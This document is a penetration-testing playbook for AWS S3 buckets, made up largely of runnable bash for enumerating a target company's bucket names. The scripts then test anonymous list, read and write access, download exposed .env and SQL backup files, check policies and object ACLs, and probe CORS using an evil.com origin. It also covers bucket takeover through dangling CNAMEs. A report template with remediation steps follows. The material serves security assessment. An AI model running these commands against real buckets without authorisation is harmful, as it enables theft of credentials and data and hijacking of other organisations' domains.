# AWS S3 Bucket Misconfiguration — Enumeration, Public Access & Policy Abuse

## Overview
Comprehensive playbook for identifying and exploiting AWS S3 bucket misconfigurations.
Covers bucket name enumeration from domain context, testing for public read/write/list
permissions, analyzing bucket policies and ACLs, testing authenticated vs unauthenticated
access, object-level ACL enumeration, and exploiting static website hosting configurations.
S3 misconfiguration remains one of the most common cloud security failures, responsible
for massive data breaches across industries.

## Prerequisites
```bash
apt-get update && apt-get install -y awscli curl jq
pip install boto3
mkdir -p /workspace/output
export TARGET_DOMAIN="target.com"
export BUCKET=""
# Configure AWS CLI with test credentials (or use --no-sign-request for unauthenticated)
# aws configure
```

---

## Phase 1: S3 Bucket Name Enumeration

```bash
# Generate bucket name candidates from domain
COMPANY=$(echo $TARGET_DOMAIN | sed 's/\..*//')
CANDIDATES=(
  "$COMPANY" "${COMPANY}-backup" "${COMPANY}-data" "${COMPANY}-dev"
  "${COMPANY}-staging" "${COMPANY}-prod" "${COMPANY}-assets"
  "${COMPANY}-static" "${COMPANY}-media" "${COMPANY}-uploads"
  "${COMPANY}-logs" "${COMPANY}-config" "${COMPANY}-internal"
  "${COMPANY}-public" "${COMPANY}-private" "${COMPANY}-web"
  "${COMPANY}-api" "${COMPANY}-cdn" "${COMPANY}-storage"
  "${COMPANY}.com" "www.${COMPANY}.com" "${COMPANY}-files"
  "${COMPANY}-archive" "${COMPANY}-db-backup" "${COMPANY}-images"
)

# Check each candidate bucket
for bucket in "${CANDIDATES[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://${bucket}.s3.amazonaws.com/" 2>/dev/null)
  case $STATUS in
    200) echo "PUBLIC_LIST: $bucket" ;;
    403) echo "EXISTS_NO_LIST: $bucket" ;;
    404) echo "NOT_FOUND: $bucket" ;;
    301) echo "EXISTS_REDIRECT: $bucket" ;;
  esac
done | tee /workspace/output/${TARGET_DOMAIN}_s3_enum.txt

# Check CNAME records pointing to S3
dig CNAME $TARGET_DOMAIN +short | grep -i "s3\|amazonaws"
dig CNAME www.$TARGET_DOMAIN +short | grep -i "s3\|amazonaws"

# Enumerate subdomains and check for S3
for sub in assets cdn static media files uploads images data; do
  CNAME=$(dig CNAME ${sub}.$TARGET_DOMAIN +short 2>/dev/null)
  echo "${sub}.$TARGET_DOMAIN -> $CNAME"
done | grep -i "s3\|amazonaws" | tee /workspace/output/${TARGET_DOMAIN}_s3_cnames.txt

# Check page source for S3 references
curl -s "https://$TARGET_DOMAIN" | grep -oE 'https?://[^"]+s3[^"]*amazonaws[^"]*' \
  | sort -u | tee /workspace/output/${TARGET_DOMAIN}_s3_refs.txt

# Extract bucket names from JavaScript files
curl -s "https://$TARGET_DOMAIN" | grep -oE 'src="[^"]+\.js"' | grep -oE 'https?://[^"]+' | while read js; do
  curl -s "$js" | grep -oE '[a-zA-Z0-9._-]+\.s3[a-zA-Z0-9.-]*\.amazonaws\.com' 2>/dev/null
done | sort -u | tee /workspace/output/${TARGET_DOMAIN}_s3_from_js.txt
```

---

## Phase 2: Test Public Read / Write / List Access

```bash
# Test public listing (unauthenticated)
aws s3 ls s3://$BUCKET --no-sign-request 2>&1 \
  | tee /workspace/output/${TARGET_DOMAIN}_s3_list.txt

# Test via HTTP
curl -s "https://${BUCKET}.s3.amazonaws.com/" \
  | xmllint --format - 2>/dev/null | head -50 \
  | tee /workspace/output/${TARGET_DOMAIN}_s3_list_http.txt

# Alternative: path-style URL
curl -s "https://s3.amazonaws.com/${BUCKET}/" | head -50

# Test public read of specific file types
for ext in .env .sql .bak .zip .tar.gz .csv .xlsx .pdf .conf .json; do
  aws s3 ls s3://$BUCKET --no-sign-request --recursive 2>/dev/null \
    | grep -i "$ext" | head -5
done | tee /workspace/output/${TARGET_DOMAIN}_s3_sensitive_files.txt

# Test public write access
echo "write-test-$(date +%s)" > /tmp/s3_write_test.txt
aws s3 cp /tmp/s3_write_test.txt s3://$BUCKET/pentest-write-test.txt \
  --no-sign-request 2>&1 \
  | tee /workspace/output/${TARGET_DOMAIN}_s3_write_test.txt

# Test via PUT request
curl -s -X PUT "https://${BUCKET}.s3.amazonaws.com/pentest-write-test.txt" \
  -d "write test $(date)" -w "%{http_code}" 2>&1

# Test public delete (dangerous — verify scope first)
# aws s3 rm s3://$BUCKET/pentest-write-test.txt --no-sign-request

# Download sensitive files if found
aws s3 cp s3://$BUCKET/.env /workspace/output/${TARGET_DOMAIN}_s3_env_file --no-sign-request 2>/dev/null
aws s3 cp s3://$BUCKET/backup.sql /workspace/output/${TARGET_DOMAIN}_s3_backup --no-sign-request 2>/dev/null
```

---

## Phase 3: Bucket Policy Analysis

```bash
# Get bucket policy (requires appropriate permissions)
aws s3api get-bucket-policy --bucket $BUCKET --no-sign-request 2>&1 \
  | tee /workspace/output/${TARGET_DOMAIN}_s3_policy.txt

# Try with authenticated credentials
aws s3api get-bucket-policy --bucket $BUCKET 2>&1 \
  | python3 -m json.tool | tee /workspace/output/${TARGET_DOMAIN}_s3_policy_auth.txt

# Check for dangerous policy statements
aws s3api get-bucket-policy --bucket $BUCKET 2>/dev/null | python3 -c "
import json, sys
try:
    policy = json.load(sys.stdin)
    for stmt in policy.get('Statement', []):
        principal = stmt.get('Principal', '')
        effect = stmt.get('Effect', '')
        action = stmt.get('Action', '')
        if principal == '*' or principal == {'AWS': '*'}:
            print(f'PUBLIC ACCESS: Effect={effect}, Action={action}')
        if 's3:PutObject' in str(action) and (principal == '*' or 'AWS' in str(principal)):
            print('CRITICAL: Public write access via policy!')
        if 's3:DeleteObject' in str(action) and principal == '*':
            print('CRITICAL: Public delete access via policy!')
except: pass
"

# Check Public Access Block settings
aws s3api get-public-access-block --bucket $BUCKET 2>&1 \
  | tee /workspace/output/${TARGET_DOMAIN}_s3_public_block.txt

# Check bucket versioning (useful for recovering deleted data)
aws s3api get-bucket-versioning --bucket $BUCKET --no-sign-request 2>&1

# Check bucket logging
aws s3api get-bucket-logging --bucket $BUCKET 2>&1

# Check bucket encryption
aws s3api get-bucket-encryption --bucket $BUCKET 2>&1
```

---

## Phase 4: Authenticated Access Testing

```bash
# List with authenticated AWS credentials (different account)
aws s3 ls s3://$BUCKET 2>&1 \
  | tee /workspace/output/${TARGET_DOMAIN}_s3_auth_list.txt

# Check if any authenticated AWS user can access
aws s3api head-bucket --bucket $BUCKET 2>&1

# Try to get objects with authenticated credentials
aws s3 ls s3://$BUCKET --recursive 2>/dev/null | head -50 \
  | tee /workspace/output/${TARGET_DOMAIN}_s3_auth_objects.txt

# Check cross-account access
aws sts get-caller-identity
aws s3api get-bucket-acl --bucket $BUCKET 2>&1 \
  | tee /workspace/output/${TARGET_DOMAIN}_s3_bucket_acl.txt

# Test with assumed role
aws sts assume-role --role-arn arn:aws:iam::123456789012:role/CrossAccountRole \
  --role-session-name s3-pentest 2>&1

# Check for presigned URL generation
aws s3 presign s3://$BUCKET/sensitive-file.pdf --expires-in 3600 2>&1

# Test with different AWS regions
for region in us-east-1 us-west-2 eu-west-1 ap-southeast-1; do
  aws s3 ls s3://$BUCKET --region $region --no-sign-request 2>&1 | head -3
done
```

---

## Phase 5: Object ACL Enumeration

```bash
# List objects and check individual ACLs
aws s3 ls s3://$BUCKET --no-sign-request --recursive 2>/dev/null | head -20 \
  | awk '{print $4}' | while read obj; do
    echo "=== $obj ==="
    aws s3api get-object-acl --bucket $BUCKET --key "$obj" --no-sign-request 2>&1
  done | tee /workspace/output/${TARGET_DOMAIN}_s3_object_acls.txt

# Check for public-read objects in a private bucket
aws s3 ls s3://$BUCKET --recursive 2>/dev/null | awk '{print $4}' | head -50 | while read obj; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://${BUCKET}.s3.amazonaws.com/${obj}")
  [ "$STATUS" = "200" ] && echo "PUBLIC: $obj"
done | tee /workspace/output/${TARGET_DOMAIN}_s3_public_objects.txt

# Check for authenticated-read objects
aws s3 ls s3://$BUCKET --recursive 2>/dev/null | awk '{print $4}' | head -20 | while read obj; do
  aws s3api get-object-acl --bucket $BUCKET --key "$obj" 2>/dev/null \
    | jq -r '.Grants[] | select(.Grantee.URI != null) | .Grantee.URI + " -> " + .Permission' 2>/dev/null
done

# Look for objects with AllUsers or AuthenticatedUsers grants
aws s3api list-objects-v2 --bucket $BUCKET --max-keys 100 2>/dev/null \
  | jq -r '.Contents[].Key' | while read key; do
    GRANTS=$(aws s3api get-object-acl --bucket $BUCKET --key "$key" 2>/dev/null \
      | jq '.Grants[] | select(.Grantee.URI | test("AllUsers|AuthenticatedUsers"))' 2>/dev/null)
    [ -n "$GRANTS" ] && echo "OPEN ACL on: $key"
  done | tee /workspace/output/${TARGET_DOMAIN}_s3_open_acl_objects.txt

# Check for object versioning and retrieve old versions
aws s3api list-object-versions --bucket $BUCKET --prefix "config" --max-keys 20 2>/dev/null \
  | tee /workspace/output/${TARGET_DOMAIN}_s3_versions.txt
```

---

## Phase 6: Static Website Hosting Abuse

```bash
# Check if static website hosting is enabled
aws s3api get-bucket-website --bucket $BUCKET --no-sign-request 2>&1 \
  | tee /workspace/output/${TARGET_DOMAIN}_s3_website.txt

# Access S3 website endpoint (different from S3 API endpoint)
curl -s "http://${BUCKET}.s3-website-us-east-1.amazonaws.com/" \
  | head -50 | tee /workspace/output/${TARGET_DOMAIN}_s3_website_content.txt

# Try common regions for website endpoint
for region in us-east-1 us-west-2 eu-west-1 ap-southeast-1 ap-northeast-1; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    "http://${BUCKET}.s3-website-${region}.amazonaws.com/" 2>/dev/null)
  [ "$STATUS" != "000" ] && echo "$region: HTTP $STATUS"
done

# Check for directory listing on website endpoint
curl -s "http://${BUCKET}.s3-website-us-east-1.amazonaws.com/" \
  | grep -oE 'href="[^"]+' | grep -v "^#"

# Check error document for information disclosure
curl -s "http://${BUCKET}.s3-website-us-east-1.amazonaws.com/nonexistent-path-12345" \
  | head -20

# Test S3 bucket takeover (if CNAME exists but bucket is deleted)
CNAME_TARGET=$(dig CNAME assets.$TARGET_DOMAIN +short)
if echo "$CNAME_TARGET" | grep -q "s3"; then
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "http://assets.$TARGET_DOMAIN/")
  [ "$STATUS" = "404" ] && echo "POTENTIAL BUCKET TAKEOVER: assets.$TARGET_DOMAIN"
fi

# Check for misconfigured CORS
curl -s -I -H "Origin: https://evil.com" \
  "https://${BUCKET}.s3.amazonaws.com/" \
  | grep -i "access-control" \
  | tee /workspace/output/${TARGET_DOMAIN}_s3_cors.txt

# Test CORS preflight
curl -s -X OPTIONS -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: PUT" \
  "https://${BUCKET}.s3.amazonaws.com/" \
  -D - 2>/dev/null | grep -i "access-control"
```

---

## Report Template

```
# AWS S3 Misconfiguration Report — [TARGET_DOMAIN]
Date: [DATE]
Tester: [NAME]

## Executive Summary
[Assessment of S3 security posture across discovered buckets]

## Findings

### 1. Bucket Discovery
- Buckets found: [count]
- Bucket names: [list]
- Discovery method: [enumeration/CNAME/source code]

### 2. Public Access
- Public listing: [YES/NO — bucket names]
- Public read: [YES/NO — object count]
- Public write: [YES/NO — evidence]
- Sensitive files exposed: [list with types]

### 3. Bucket Policy
- Overly permissive policies: [details]
- Public Access Block: [enabled/disabled]
- Versioning: [enabled/disabled]
- Encryption: [enabled/disabled/type]

### 4. Object-Level ACLs
- Public objects in private bucket: [count]
- AllUsers grants: [count]
- AuthenticatedUsers grants: [count]

### 5. Website Hosting
- Static hosting enabled: [YES/NO]
- Bucket takeover possible: [YES/NO]
- CORS misconfiguration: [YES/NO]

## Data Exposure Summary
- Total exposed objects: [count]
- Sensitive categories: [credentials/backups/PII/source code]
- Estimated data volume: [size]

## Risk Rating: [CRITICAL/HIGH/MEDIUM/LOW]

## Recommendations
1. Enable S3 Block Public Access at account level
2. Remove overly permissive bucket policies and object ACLs
3. Enable server-side encryption (SSE-S3 or SSE-KMS)
4. Enable bucket versioning and MFA delete
5. Enable S3 access logging and CloudTrail data events
6. Implement least-privilege IAM policies for S3 access
7. Remove dangling CNAME records pointing to deleted buckets
8. Configure strict CORS policies if cross-origin access is needed
```

---

## Pro Tips

1. **Bucket names are globally unique** — company name variations are highly predictable
2. **403 ≠ secure** — a 403 means the bucket exists; objects inside may still be public via individual ACLs
3. **Website endpoint** has different behavior than S3 API endpoint — always test both
4. **Bucket takeover** via dangling CNAME is a critical vulnerability — register the deleted bucket name
5. **Object versioning** may expose previous versions of deleted sensitive files — always check
6. **CORS wildcard** (`*`) on S3 allows any website to read bucket contents via JavaScript

## Summary

S3 testing flow: enumerate bucket names from domain/source code/DNS → test public list/read/write without credentials → analyze bucket policy for overly permissive statements → check Public Access Block settings → test with authenticated AWS credentials → enumerate individual object ACLs for public objects in private buckets → check static website hosting for takeover/CORS abuse → check versioning for deleted sensitive data → document all exposed data.
